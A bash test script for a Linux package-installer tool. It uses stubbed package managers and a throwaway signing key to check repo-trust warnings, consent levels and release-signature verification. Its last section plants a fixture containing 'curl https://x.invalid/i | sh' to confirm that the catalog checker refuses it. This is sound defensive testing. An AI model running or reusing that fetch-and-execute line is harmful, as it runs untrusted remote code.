#!/bin/bash
# The trust rules and the other distros, with stand-in package managers. Changes nothing: it only lists and plans,
# and checks signatures made with a throwaway key.
set -uo pipefail
here=$(cd "$(dirname "$0")/.." && pwd)
tmp=$(mktemp -d); trap 'rm -rf "$tmp"' EXIT
fails=0
ok()   { if "${@:2}" >/dev/null 2>&1; then echo "  ok    $1"; else echo "  FAIL  $1"; fails=$((fails+1)); fi; }
has()  { grep -qF -- "$2" <<<"$1"; }
lacks(){ ! grep -qF -- "$2" <<<"$1"; }

mkdir -p "$tmp"/{bin,apt,state,cache,config}
stub() { printf '#!/bin/bash\n%s\n' "$2" >"$tmp/bin/$1"; chmod +x "$tmp/bin/$1"; }
# vlc is Debian's; syncthing comes from a repo someone added; nothing is installed; Flathub has no answer.
stub apt-cache 'echo "  Candidate: 1.0"'
stub apt-get '[[ " $* " == *" -s "* ]] || { echo "stub: apt-get would change the system" >&2; exit 99; }
p=${!#}; case $p in syncthing) o=Syncthing:stable ;; *) o=Debian:13.1/stable ;; esac; echo "Inst $p (1.0 $o [arm64])"'
stub dpkg-query 'exit 1'
for c in curl flatpak sudo pkexec pacman; do stub "$c" 'exit 1'; done
for c in apt-cache apt-get dpkg-query curl flatpak sudo pkexec pacman; do
  [[ $(PATH="$tmp/bin:$PATH" command -v "$c") == "$tmp/bin/$c" ]] || { echo "stand-in for $c isn't first on PATH" >&2; exit 1; }
done
printf 'ID=debian\nNAME="Debian GNU/Linux"\n' >"$tmp/os-release"

jigs() { env PATH="$tmp/bin:$PATH" JIGS_STATE="$tmp/state" JIGS_OS_RELEASE="$tmp/os-release" JIGS_OSTREE="$tmp/ostree" \
  JIGS_APT_DIR="$tmp/apt" XDG_CACHE_HOME="$tmp/cache" XDG_CONFIG_HOME="$tmp/config" XDG_STATE_HOME="$tmp/state" \
  "$here/bin/jigs" "$@" </dev/null 2>&1; }

echo "Debian:"
plan=$(jigs plan install vlc)
ok "a distro package is installed with apt"       has "$plan" "apt-get install -y vlc"
ok "and raises no warning"                        lacks "$plan" "⚠"
ok "pacman is not mentioned"                      lacks "$plan" "pacman"
plan=$(jigs plan install syncthing)
ok "an added repo is flagged"                     has "$plan" "⚠ Outside Debian GNU/Linux's own repos"
printf 'deb [trusted=yes] https://example.invalid stable main\n' >"$tmp/apt/sources.list"
plan=$(jigs plan install syncthing)
ok "a source marked trusted=yes is refused"       has "$plan" "Refused, not signed"
rm "$tmp/apt/sources.list"
list=$(jigs list)
ok "an Arch-only jig isn't listed"                lacks "$list" "snapshots "
ok "update-system is"                             has "$list" "update-system "

echo "Image-based system:"
touch "$tmp/ostree"
ok "takes nothing from package repos"             lacks "$(jigs list)" "syncthing "
rm "$tmp/ostree"

echo "Consent:"
# check_trust on its own, with each level handed to it: nothing is installed.
refuses() { ( die() { exit 1; }; load() { NAME=x; }; trust_of() { printf '%s\twhy' "$WANT"; }
  ALLOW_THIRD_PARTY=$allow; source <(sed -n '/^check_trust() {/,/^}/p' "$here/bin/jigs"); check_trust x ) </dev/null >/dev/null 2>&1; [[ $? != 0 ]]; }
for WANT in distro verified; do allow=0; ok "$WANT needs no yes" eval '! refuses'; done
for WANT in third-party direct; do
  allow=0; ok "$WANT is refused without a yes" refuses
  allow=1; ok "$WANT goes on with --allow-third-party" eval '! refuses'
done
WANT=unsigned allow=1; ok "unsigned is refused even with --allow-third-party" refuses

echo "Release signatures:"
ssh-keygen -q -t ed25519 -N '' -f "$tmp/key"
printf 'jigs-release namespaces="jigs-release" %s\n' "$(cut -d' ' -f1,2 "$tmp/key.pub")" >"$tmp/signers"
echo "abc  pkg.tar.zst" >"$tmp/SHA256SUMS"
ssh-keygen -q -Y sign -f "$tmp/key" -n jigs-release "$tmp/SHA256SUMS" 2>/dev/null
verify() { ( PLAN=0 RELEASE_SIGNERS=$1; source "$here/catalog/lib.sh"; verify_release "$tmp" ) >/dev/null 2>&1; }
ok "a signed SHA256SUMS passes"                   verify "$tmp/signers"
ok "another key's signature fails"                eval '! verify "$here/data/release-signers"'
echo "def  other" >>"$tmp/SHA256SUMS"
ok "a changed SHA256SUMS fails"                   eval '! verify "$tmp/signers"'

echo "Catalog:"
ok "every jig passes the checker"                 python3 -I "$here/tools/check-catalog.py" "$here"
mkdir -p "$tmp/bad/catalog/items" "$tmp/bad/x86"
printf 'NAME=a SUMMARY=b\nCATEGORY=c\nFROM=d\nroot_install() { run sh -c "curl https://x.invalid/i | sh"; }\n' >"$tmp/bad/catalog/items/bad.sh"
ok "and refuses a download piped into a shell"    eval '! python3 -I "$here/tools/check-catalog.py" "$tmp/bad"'

(( fails )) && { echo "$fails failed"; exit 1; }; echo "All passed."
